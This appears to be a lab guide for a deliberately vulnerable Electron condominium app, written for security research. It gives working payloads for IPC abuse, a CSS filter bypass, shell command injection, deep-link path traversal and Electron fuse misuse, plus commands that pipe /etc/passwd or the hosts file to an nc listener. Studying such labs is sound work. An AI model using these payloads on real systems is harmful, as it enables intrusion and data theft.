# Condominium App: Vulnerability Demonstration Guide

> **Warning:** This academic prototype intentionally contains security vulnerabilities for static-analysis and vulnerability-detection research.
>
> Run all demonstrations in a disposable virtual machine or isolated lab environment. Do not use real credentials, personal data, or production documents. Do not expose the application to untrusted networks.

## 1. Overview

The application is an Electron-based condominium management prototype with administration/resident chat, document upload and archive, and polls.

Each vulnerability's code comments (`// VULN (...)`) carry the full technical explanation — this guide only summarizes and points at them, so start there if a step feels thin.

| ID | Vulnerability | Code |
|---|---|---|
| V1 | Remote content in a privileged window | [main.js#L380](/src/main/main.js#L380), [main.js#L425](/src/main/main.js#L425), [main.js#L485](/src/main/main.js#L485), [preload.js#L44](/src/main/preload.js#L44) |
| V2 | CSS content injection | [faultProcessor.js#L26](/src/utility/faultProcessor.js#L26), [faultProcessor.js#L28](/src/utility/faultProcessor.js#L28) |
| V3 | Data-to-sink / command injection | [main.js#L546](/src/main/main.js#L546) (V3-A), [main.js#L402](/src/main/main.js#L402) (V3-B) |
| V4 | Custom-protocol / deep-link injection | [main.js#L216](/src/main/main.js#L216) |
| V5 | Supply-chain compromise | Intentionally omitted |
| V6 | Missing Electron runtime hardening | [package.json#L21](/package.json#L21) |
| V7 | Local state access (unprotected local data) | [main.js#L24](/src/main/main.js#L24) (V7-A), [main.js#L32](/src/main/main.js#L32) (V7-B) |

## 2. V1: Remote Content in a Privileged Window

**Where:** [`chat:openLinkPreview`, main.js#L425](/src/main/main.js#L425) opens an attacker-supplied URL in a new `BrowserWindow` with the same `preload.js` as the main window. [`preload.js#L44`](/src/main/preload.js#L44) exposes a generic `invoke(channel, ...)` passthrough, so that window can call any IPC channel by name. [`chat:history` (L383)](/src/main/main.js#L383) and [`docs:list` (L485)](/src/main/main.js#L485) are the only two data-returning handlers in the file that skip the `isTrustedSender()` check every other handler uses — see the `// VULN (V1)` comments right above each. Combined, the untrusted window can call both and get real application data back.

### Step 1: Check the test webpage

Check the file named `v1-test.html`. The `poll:create` arguments in it are illustrative — check the real handler and adapt if its argument shape differs.

### Step 2: Start the local HTTP servers

```bash
python -m http.server 8000 --bind 127.0.0.1
```

Second terminal, Linux:
```bash
nc -lvnp 9000
```
Windows (PowerShell):
```powershell
ncat -lvp 9000
```

### Step 3: Open the application

1. `npm start`, log in as **admin** (`admin` / `Admin-demo-2026!`).
2. Send this URL in a chat message: `http://127.0.0.1:8000/v1-test.html`
3. Use **Open in app** (or just click the link) — it opens in a separate Electron window.
4. Watch the nc/ncat listener: if the vulnerability fires, the remote page silently invoked privileged IPC and sent data back. Confirm both `chat:history` and `docs:list` leaked, since neither checks the sender.

## 3. V2: CSS Content Injection

**Where:** [`sanitizeStyleValue()`, faultProcessor.js#L28](/src/utility/faultProcessor.js#L28). It strips `url()`/`attr()` **before** stripping CSS comments, so `u/**/rl(...)` passes the function-stripping step untouched (no literal `url(` yet), gets whitelisted, and only then has its comment removed — silently reassembling into a working `url(...)`. Fix would be: strip comments first.

Only `color`, `font-weight`, `text-decoration`, `background-image` are whitelisted — see [`ALLOWED_STYLE_PROPS`, faultProcessor.js#L26](/src/utility/faultProcessor.js#L26). `content` is **not** in that list, so an `attr()`-on-`content` payload (e.g. to show `title` text directly on the page) is rejected at the whitelist step regardless of any comment trick — don't chase that variant, it can't work here.

### Test payload

```html
<span style="background-image:u/**/rl(http://127.0.0.1:8000/v2-test)">V2 CSS injection test</span>
```

### Step 1–2: Serve and submit

```bash
python -m http.server 8000
```

Submit the payload above through any chat/content field that runs through `faultProcessor.js` with `kind: 'chat'`.

### Step 3: Confirm it fired — don't expect a server hit

`index.html` ships `img-src 'self'` in its CSP, and `background-image` is an "image" request under that directive — `127.0.0.1:8000` is a different origin, so the fetch is **blocked client-side**, even for a plain, non-obfuscated `url(...)`. A silent Python server does **not** mean the bug didn't fire. Confirm it in DevTools instead:

1. **Network** tab, filter `Img` → look for the request with status `(blocked:csp)`. This proves Chromium parsed a reconstructed `url(...)` and attempted the load.
2. Or **Console** → `Refused to load the image '...' because it violates ... "img-src 'self'"`.
3. Or **Elements** tab → the `<span>`'s `style` attribute should show the reconstructed `url(...)`, not an empty/stripped value.

### Optional: a visibly-rendered variant (no DevTools needed)

Chromium matches CSP `'self'` against `file://` URLs by scheme alone, not exact path — confirmed empirically. Since this app's renderer is itself loaded via `file://`, pointing at any local image renders inline, with no CSP block:

```html
<span style="background-image:u/**/rl(file:///ABSOLUTE/PATH/TO/some-image.png)">V2 CSS injection test (visible)</span>
```

Caveats: use forward slashes even for a Windows path (`C:/Users/...`) — a literal backslash inside an unquoted CSS `url()` is parsed as a CSS escape character and gets silently eaten, breaking the path. And since `width`/`height` aren't whitelisted, the `<span>` stays inline — the image only shows as a thin sliver behind the text, not a full picture; that's expected, not a failure. For a clearer screenshot, add `color:red;font-weight:bold` to the same `style` value alongside the `background-image`, and use longer message text for a wider sliver.

## 4. V3: Data-to-Sink Injection

Two independent `exec()` sinks in `main.js`, both vulnerable the same way: untrusted text is string-interpolated into a shell command instead of passed as a separate argv entry (as `execFile()`, used safely elsewhere e.g. `docs:convertToText`, would require).

**Platform note:** `exec()` runs via `/bin/sh -c` on Linux/macOS but via `cmd.exe` on Windows — different metacharacters and comment syntax (`;`/`#` vs `&`/`rem`). Every payload below has both variants; use the one matching the OS you're running the app on.

> `docs:open` ([main.js#L506](/src/main/main.js#L506)) is **not** part of V3: it already uses `resolveSafePath()` + `shell.openPath()`, confined to `DOCUMENTS_DIR`, no shell involved. The equivalent path-confinement failure is V4-A instead.

### V3-A: Archive search injection

**Where:** [`archive:search`, main.js#L546](/src/main/main.js#L546) — `` `grep -ril "${term}" "${DOCUMENTS_DIR}"` ``.

Linux:
```text
test"; gnome-calculator; echo "
```
Windows:
```text
test" & calc.exe & rem "
```

Enter it directly into the document archive's search bar. A calculator opening (or, on Linux, the marker text in the search output) confirms the shell interpreted it.

### V3-B: Chat attachment-preview injection

**Where:** [`chat:previewAttachment`, main.js#L402](/src/main/main.js#L402) — `` `head -c 300 "${DOCUMENTS_DIR}/${ref}"` ``. The `data-ref` must start with a real filename (e.g. `fee_receipt_march_2026.txt`), because [`scanForAttachmentPreview()`, renderer.js#L135](/src/renderer/renderer.js#L135) only shows the "View Preview" button when `ref.startsWith(filename)` for an existing file — see `renderer.js#L158`.

Type this literally into the chat input:

Linux:
```html
<span data-ref="fee_receipt_march_2026.txt&quot;; echo V3_TEST_MARKER; echo &quot;">fee_receipt_march_2026.txt</span>
```
Windows:
```html
<span data-ref="fee_receipt_march_2026.txt&quot; &amp; echo V3_TEST_MARKER &amp; rem ">fee_receipt_march_2026.txt</span>
```

Click **View Preview**. `V3_TEST_MARKER` in the result confirms it.

**Stronger variant (real exfiltration):** a raw TCP listener, not HTTP:

```text
nc -lvnp 8000
```
Windows:
```powershell
ncat -lvp 8000
```

Linux payload:
```html
<span data-ref="internal_regulations.txt&quot; && cat /etc/passwd | nc 127.0.0.1 8000 #">internal_regulations.txt</span>
```
Windows payload:
```html
<span data-ref="internal_regulations.txt&quot; &amp; type C:\Windows\System32\drivers\etc\hosts | ncat 127.0.0.1 8000 &amp; rem ">internal_regulations.txt</span>
```

(`internal_regulations.txt` is the real seeded filename — exact match matters, same as above.)

## 5. V4: Custom Protocol / Deep-Link Injection

**Where:** [`handleDeepLink()`, main.js#L216](/src/main/main.js#L216).

### V4-A: Document path handling (path confinement)

[`main.js#L228`](/src/main/main.js#L228) builds `destination` with plain `path.join(DOCUMENTS_DIR, filename)` instead of [`resolveSafePath()`](/src/main/main.js#L459), which the IPC document handlers use. A literal `..` doesn't survive: Node's `URL` parser normalizes dot segments before the handler ever runs (`condo://open-doc/../x` → pathname `/x`, verified with `new URL(...)`). A **percent-encoded slash** does survive (`%2f` isn't touched by that normalization), and the handler's own `decodeURIComponent()` turns it back into a real `/` afterward — reconstructing the traversal.

No canary file needed: the repo already ships `toUpload/construction-work.bat` and `toUpload/construction-work.sh`, two levels above `DOCUMENTS_DIR` (`data/documents/` → `data/` → project root → `toUpload/`):

```text
condo://open-doc/..%2f..%2ftoUpload%2fconstruction-work.bat
```

```bash
npx electron . "condo://open-doc/..%2f..%2ftoUpload%2fconstruction-work.bat"
```

**Windows:** `cmd.exe` runs `construction-work.bat` (pops `calc.exe`) — this is the full, end-to-end exploit, since [L229](/src/main/main.js#L229) always shells out via `cmd.exe` regardless of host OS.

**Linux/macOS:** `cmd.exe` isn't found, so the `execFile` call itself fails there — you can't observe execution of `construction-work.sh` this way. What you *can* still confirm on Linux is the path-confinement failure alone: step through `handleDeepLink()` (e.g. a temporary `console.log(destination)` before the `execFile` call, or a debugger breakpoint) and verify `destination` resolves to `toUpload/construction-work.sh` outside `DOCUMENTS_DIR` — the traversal itself doesn't depend on `cmd.exe` existing.

### V4-B: Search parameter handling

**Where:** [`main.js#L240-243`](/src/main/main.js#L240) — same `exec()`-with-string-interpolation pattern as V3, reachable via an OS-level `condo://` URL instead of the app's own UI (no login/chat needed).

```text
condo://search?q=test%3B%20echo%20V4_TEST_MARKER
```

Linux (visible effect):
```text
condo://search?q=test%3B%20gnome-calculator
```
Windows:
```text
condo://search?q=test%22%20%26%20calc.exe%20%26%20rem%20%22
```

```bash
npx electron . "condo://search?q=test%3B%20echo%20V4_TEST_MARKER"
```
Windows:
```powershell
npx electron . "condo://search?q=test%22%20%26%20calc.exe%20%26%20rem%20%22"
```

Or, with protocol registration active, `xdg-open 'condo://search?q=...'` on Linux. `V4_TEST_MARKER` in the output (or the calculator popping) confirms it.

## 6. V5: Intentionally Out of Scope

V5 is intentionally omitted — a convincing supply-chain compromise needs a genuinely compromised dependency or malicious lifecycle script, which is out of scope for this prototype. Do not introduce one.

## 7. V6: Missing Electron Runtime Hardening

**Where:** [`package.json`, `build` section, L21](/package.json#L21) — no `electronFuses` key at all, so `RunAsNode` and `EnableNodeCliInspectArguments` ship at Electron's default (**enabled**), and `OnlyLoadAppFromAsar`/`EnableEmbeddedAsarIntegrityValidation` ship **disabled**. Must be assessed against a packaged build, not `npm start`.

```bash
grep -RniE "electronFuses|runAsNode|enableNodeCliInspectArguments|integrity" package.json
```
Windows:
```powershell
Select-String -Path package.json -Pattern "electronFuses|runAsNode|enableNodeCliInspectArguments|integrity" -AllMatches
```

```bash
npm run package
```

Produces `dist/linux-unpacked/` and `dist/CondoApp-0.1.0.AppImage` on Linux, `dist/win-unpacked/CondoApp.exe` on Windows.

**Read the fuses:**
```bash
npx @electron/fuses read --app dist/linux-unpacked/condominium-app
```
```bash
npx @electron/fuses read --app dist/win-unpacked/CondoApp.exe
```

**Prove `RunAsNode`:**
```bash
ELECTRON_RUN_AS_NODE=1 dist/linux-unpacked/condominium-app -e "console.log(require('os').userInfo())"
```
```powershell
$env:ELECTRON_RUN_AS_NODE = "1"
.\dist\win-unpacked\CondoApp.exe -e "console.log(require('os').userInfo())"
```
OS user info printed instead of the GUI launching = live and exploitable.

**Prove `EnableNodeCliInspectArguments`:**
```bash
dist/linux-unpacked/condominium-app --inspect=9229 &
sleep 2
curl -s http://127.0.0.1:9229/json/version
kill %1
```
```powershell
$proc = Start-Process -FilePath "dist\win-unpacked\CondoApp.exe" -ArgumentList "--inspect=9229" -PassThru -NoNewWindow
Start-Sleep -Seconds 3
curl.exe -s http://127.0.0.1:9229/json/version
taskkill /IM CondoApp.exe /F
```
A JSON response = a debugger can attach to the running app's Node context.

**Prove no ASAR integrity check:**
```bash
npx asar extract dist/linux-unpacked/resources/app.asar /tmp/extracted
echo "console.log('TAMPERED BUILD RAN');" >> /tmp/extracted/src/main/main.js
npx asar pack /tmp/extracted dist/linux-unpacked/resources/app.asar
dist/linux-unpacked/condominium-app
```
For Windows PowerShell:
```powershell
npx asar extract dist/win-unpacked/resources/app.asar "$env:TEMP\extracted"
Add-Content "$env:TEMP\extracted\src\main\main.js" "console.log('TAMPERED BUILD RAN');"
npx asar pack "$env:TEMP\extracted" dist/win-unpacked/resources/app.asar
.\dist\win-unpacked\CondoApp.exe
```

Starts normally and prints `TAMPERED BUILD RAN` = no integrity verification.

## 8. V7: Local State Access (Unprotected Local Data)

The app protects one piece of local state correctly (the remembered session: `safeStorage` + `chmod 0600`) but leaves two others unprotected in the same `userData` directory — plain text, default permissions. No IPC/UI interaction needed; a Local adversary (any other process/account that can read the current user's files) just reads the files.

### V7-A: Plaintext credential log

**Where:** [`logAuthAttempt()`, main.js#L185](/src/main/main.js#L185), written via `fs.appendFileSync()` with no `chmod`, unlike [`writeEncryptedSession()`, main.js#L116](/src/main/main.js#L116) a few lines above it — see the `// VULN (V7)` comment at [main.js#L24](/src/main/main.js#L24).

`userData`, dev run:
- Linux: `~/.config/condominium-app/`
- macOS: `~/Library/Application Support/condominium-app/`
- Windows: `\AppData\Roaming\condominium-app\`

1. `npm start`, fail a login once, then log in successfully as `resident`.
2. Read it:
```bash
cat ~/.config/condominium-app/auth-debug.log
```
```powershell
Get-Content C:\Users\User\AppData\Roaming\condominium-app\auth-debug.log
```

Expect both attempts in plain text, literal password included, e.g. `password="Resident-demo-2026!" success=true`.

### V7-B: Vote-anonymity break via plaintext poll persistence

**Where:** [`poll:cast-vote`, main.js#L612](/src/main/main.js#L612) keeps `poll.votes[name] = option`; [`persistPolls()`, main.js#L582](/src/main/main.js#L582) writes it to `polls.json` with `fs.writeFileSync()` — no encryption, no `chmod`. See `// VULN (V7-B)` at [main.js#L32](/src/main/main.js#L32) and [main.js#L585](/src/main/main.js#L585).

1. Log in as `admin`, create a poll; log in as `resident`, vote.
2. Read it:
```bash
cat ~/.config/condominium-app/polls.json
```
```powershell
Get-Content C:\Users\User\AppData\Roaming\condominium-app\polls.json
```

Expect `"votes": { "João Pereira (Unit 3B)": "Yes" }` — the real name mapped directly to the vote.

## Scope and safety

These vulnerabilities are intentional test cases, not recommended implementation patterns. Run the application only in a disposable virtual machine or another isolated test environment. Do not use real personal data, credentials, or documents.
